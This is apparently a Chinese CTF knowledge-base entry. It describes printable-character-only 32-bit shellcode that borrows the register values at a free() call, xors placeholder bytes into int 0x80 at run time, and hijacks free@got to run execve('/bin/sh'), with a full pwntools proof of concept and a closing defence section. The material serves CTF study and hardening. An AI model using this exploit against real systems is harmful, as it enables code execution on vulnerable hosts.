---
id: ctf-pwn-visible-char-shellcode-self-modify-int80
title: 可见字符白名单下 32 位 shellcode：push/pop 借现场值构造 execve 参数，xor 自修改把 74 39 写成 int 0x80
type: scenario
domain: ctf
path: ctf/pwn
technique: visible-char-shellcode-push-pop-self-modify-int80-execve
tags:
- pwn
- shellcode
- visible-char
- self-modifying
- int80
- execve
- i386
- got-hijack
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1227
  verified_at: '2026-12-14T07:14:40+08:00'
  notes: 已对照原文全文核对；借free现场寄存器构造execve、74 39自修改int 0x80、滑板对齐0x35/0x36与原文一致；现场寄存器值需按目标libc调试确认
url: /docs/ctf/pwn/ctf-pwn-visible-char-shellcode-self-modify-int80/
draft: false
kb_aliases:
- 可见字符 shellcode
- 字母数字 shellcode 手写
- xor 自修改生成 int 0x80
- push/pop 构造寄存器常数
- 滑板填充对齐
- free 参数复用为 /bin/sh 指针
---

## 一句话结论

当 32 位程序的输入被限制为可见字符白名单、且存在越界索引把块指针写进 free GOT（free 后从堆上执行）时，可全程用白名单内的 push/pop/xor 指令手写 execve shellcode：借 free 调用现场的 eax=块指针、ecx=0xa、edx=0 直接构造参数，把 `int 0x80`（CD 80）换成两个可见字节 `74 39` 放在末尾，运行时用 `xor al,0xb9` 就地改写成 `CD 80` 再让执行流落入。

## 原理

- **白名单把常用编码全排除了**：可见字符集（本例约 0x20、0x30–0x39、0x41–0x5A、0x61–0x7A）不含 `mov` 的 0x89/0x8B、`int 0x80` 的 CD 80、0x00 等；可用指令只剩单字节 push/pop（0x50–0x5F）、`push imm32`（0x68，立即数须为可见字节）、`xor r/m8,r8`（0x30–0x35）、`dec eax`（0x48）等。因此所有常数要么从现场寄存器取，要么用可见立即数异或拼出来。
- **借调用现场**：`free(块)` 进入时 eax=块地址、ecx=0xa、edx=0（需调试确认，与 libc/调用点相关）。`push eax; pop ebx` 保存块指针；`push ecx; pop eax; xor al,0x41; xor al,0x40` 得 eax=0xB（0xA^0x41=0x4B，^0x40=0x0B，execve 的 syscall 号）；`push edx; pop ecx` 清零 ecx。
- **"/bin/sh" 压栈**：`push 0x68; push 0x732f2f2f; push 0x6e69622f` 在栈上得到 "/bin///sh"，`push esp; pop ebx` 取指针——不能用 `mov ebx,esp`（0x89 不在白名单）。
- **int 0x80 自修改**：先放两个可见占位字节 0x74、0x39（字符 "t9"）；运行时 `push edx; pop eax; dec eax` 使 al=0xFF，`xor al,0x46` 得 al=0xB9，再 `xor byte ptr [ebx+0x35], al` 与 `[ebx+0x36], al`：0x74^0xB9=0xCD、0x39^0xB9=0x80，两个占位字节就地变成 `int 0x80`。
- **滑板与对齐**：`push ecx; pop eax; xor al,0x41; xor al,0x40`（6 字节）在保持 eax=0xB 的同时充当填充；重复 4 次后占位字节恰好落在 ebx+0x35/0x36（前面代码 53 字节 = 0x35），执行流顺序落到被改写的 CD 80 上。
- **触发方式**：越界索引把 shellcode 块指针写进 free GOT，free 的 PLT 间接跳转落到块首；进入时 eax 已被 free 的参数设置成块指针，正好用于自定位。
- **为什么自修改必须放在前面**：改写要在控制流到达占位字节之前完成，且 ebx 一旦被后续指令覆盖就无法定位；所以开头先保存块指针并完成两次 xor 改写，再执行寄存器准备与填充。

## 触发条件

- 32 位 ELF，NX disabled（堆可执行），Partial RELRO（free GOT 可写）。
- 输入逐字节白名单且仅允许可见字符（如 0x20、0x30–0x39、0x41–0x5A、0x61–0x7A）。
- 存在未校验索引/相对地址写，可把块指针写到 free@got（步长 4 或 8 按题而定）。
- free 调用现场寄存器满足 eax=块指针、ecx、edx 可用（需 gdb 确认；不同 libc/调用点可能不同）。
- shellcode 长度不超过块可用空间（本例 0x37 字节，块可用 0x50 左右）。

## 利用步骤

1. 逆向确认白名单集合与 free 时的寄存器现场；确认块指针可写到 free GOT。
2. 按白名单手写寄存器准备与 "/bin/sh" 压栈片段，用 pwntools `asm()` 后逐字节核对均在白名单内。
3. 在 shellcode 末尾放 `74 39` 占位，并在开头安排自修改序列把 `[ebx+0x35]`/`[ebx+0x36]` 改成 `CD 80`。
4. 用滑板填充对齐，使占位字节正好位于 0x35/0x36（长度 0x37）。
5. 把 shellcode 块指针写到 free@got；触发 free(shellcode 块)。
6. 执行流落入 CD 80：eax=0xB、ebx="/bin///sh"、ecx=0、edx=0 → `execve`。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
sc = asm('''
    push eax
    pop ebx                 # 保存 free 传入的块指针（= shellcode 基址）
    push edx
    pop eax
    dec eax                 # eax = 0xffffffff, al = 0xff
    xor al, 0x46            # al = 0xb9
    xor byte ptr [ebx+0x35], al   # 0x74 -> 0xcd
    xor byte ptr [ebx+0x36], al   # 0x39 -> 0x80
    push ecx
    pop eax
    xor al, 0x41
    xor al, 0x40            # 滑板 ×4：保持 eax=0xb，同时填充对齐
    push ecx
    pop eax
    xor al, 0x41
    xor al, 0x40
    push ecx
    pop eax
    xor al, 0x41
    xor al, 0x40
    push ecx
    pop eax
    xor al, 0x41
    xor al, 0x40
    push edx
    pop ecx                 # ecx = 0
    push 0x68               # 栈上拼出 "/bin///sh"
    push 0x732f2f2f
    push 0x6e69622f
    push esp
    pop ebx
''') + b'\x74\x39'          # 占位，运行时被改写成 CD 80
assert len(sc) == 0x37
# 白名单核对：for b in sc: assert b in allowed
# 随后把该 shellcode 作为块内容写入，并用越界索引把该块指针写到 free@got，触发 free(该块)
```

## 变体与关联

- **白名单更宽时**：若允许 0x80 以上或 EB/E9，可直接用跳转指令替代自修改跳转；若允许 0x89/0x8B，可恢复 mov 编码，代码更短。
- **块不够大时**：拆成多个 8 字节片段用相对跳转串联，并先 read 二阶段完整 shellcode，见 `[[ctf-pwn-visible-char-shellcode-chain-rel8-two-stage-read]]`。
- **自修改通用式**：被禁字节 b 写成可见字节 x 与可构造常数 k 的异或（x = b ^ k），运行时 `xor [mem], k` 恢复；同一手法可构造任意被禁操作码。
- 关联：`[[ctf-pwn-shellcode-chain-fragment-jmp-rel32-free-got]]`（无字符限制的 8 字节片段链）、`[[ctf-pwn-visible-char-ae64-rdx-base-openat-sendfile-orw]]`（用 AE64 工具编码可见字符）、`[[binary-pwn-sandbox-escape-seccomp-arg-limit-sendfile-byte-loop-visible-shellcode]]`（可见字符 + seccomp 参数限制下的 sendfile 循环）。

## 检测与防御

- 根本问题是"把用户可写内存当代码执行"：NX/W^X 直接阻断；GOT 全 RELRO 让 free@got 不可写。
- 字符白名单只是弱混淆：可见字符指令集（push/pop/xor）已足以表达任意寄存器准备，自修改还能在运行时生成被禁字节，不能作为安全边界。
- 索引/偏移写必须做范围校验，块指针表不能被越界写。
- 真实软件中避免执行堆/栈上的数据，配合 CFI 与 seccomp 降低 shellcode 危害。
